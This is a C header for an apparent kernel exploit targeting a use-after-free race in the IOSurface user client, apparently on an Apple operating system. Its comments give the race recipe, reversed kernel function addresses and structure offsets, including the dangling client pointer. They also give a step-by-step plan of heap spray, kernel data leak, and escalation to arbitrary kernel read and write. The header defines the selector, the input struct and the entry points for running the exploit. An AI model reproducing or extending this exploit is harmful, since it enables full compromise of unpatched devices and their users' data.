#ifndef IOSURFACE_NOTIFY_UAF_H
#define IOSURFACE_NOTIFY_UAF_H

#include <stdint.h>
#include <stdbool.h>

// IOSurface register-after-teardown UAF
//
// 27.0.1: registerEventNotifier (sel 17) has NO torn-down check.
// 27.2 fix: ldrb w8,[client,#0xf1]; tbz → reject if torn down.
//
// Race: close conn + register notification concurrently.
// If registration lands AFTER removeEventNotifierClient cleanup
// but BEFORE the client object is freed:
//   → notification node at root+0x188 holds stale client ptr at node+0x58
//   → next notification fire dereferences freed memory at client+0xd8
//
// Delivery path (reversed from IOSurface_2701):
//   sub_fffffff00a348cb0: walks root+0x188, loads node+0x58 (client),
//     calls sub_fffffff00a352908(client, node, event, param)
//   sub_fffffff00a352908: locks client+0xd8, calls process(client, param, &buf),
//     sends async result via node+0x10 (our Mach port).
//
// Exploitation:
//   1. Spray IOSurface connections → reclaim freed client with valid object
//   2. Trigger notification → handler uses reclaimed client (no crash)
//   3. Async result sent to our port → kernel data leak
//   4. Iterate: use leak to build arbitrary kread, then kwrite

#define NOTIFY_UAF_MAX_ATTEMPTS     5000
#define NOTIFY_UAF_SPRAY_CONNS      64
#define NOTIFY_UAF_LOG_SIZE         16384

// IOSurface external method selector for registerEventNotifier
// Dispatch table entry: sin=0, stin=0x18, flag=1 (async)
#define IOSURF_SEL_REGISTER_NOTIFY  17

// Struct input layout for selector 17 (24 bytes)
// Reversed from sub_fffffff00a348ab0:
//   +0x00: event_type (uint64) — duplicate check field (node+0x20)
//   +0x08: event_id   (uint64) — duplicate check field (node+0x28)
//   +0x10: param      (uint64) — stored at node+0x50
typedef struct {
    uint64_t event_type;
    uint64_t event_id;
    uint64_t param;
} __attribute__((packed)) notify_struct_input_t;
_Static_assert(sizeof(notify_struct_input_t) == 0x18, "struct must be 24 bytes");

// Notification node layout (site.IOSurfaceNotifyRequest):
//   +0x00: next (linked list)
//   +0x08: prev
//   +0x10: async reference data (callback info from IOConnectCallAsyncMethod)
//   +0x20: event_type
//   +0x28: event_id
//   +0x50: param
//   +0x58: client (IOSurfaceRootUserClient*) — THE DANGLING POINTER

typedef struct {
    bool     completed;
    bool     success;

    int      attempts;
    int      register_ok;
    int      register_fail;
    int      register_after_close;

    bool     uaf_confirmed;
    uint64_t leaked_vals[4];
    int      leaked_count;

    bool     kread_ok;
    bool     kwrite_ok;

    uint64_t elapsed_ms;

    int      logbuf_len;
    char     logbuf[NOTIFY_UAF_LOG_SIZE];
} notify_uaf_result_t;

void notify_uaf_run(notify_uaf_result_t *result);

bool notify_uaf_trigger(notify_uaf_result_t *result);

#endif
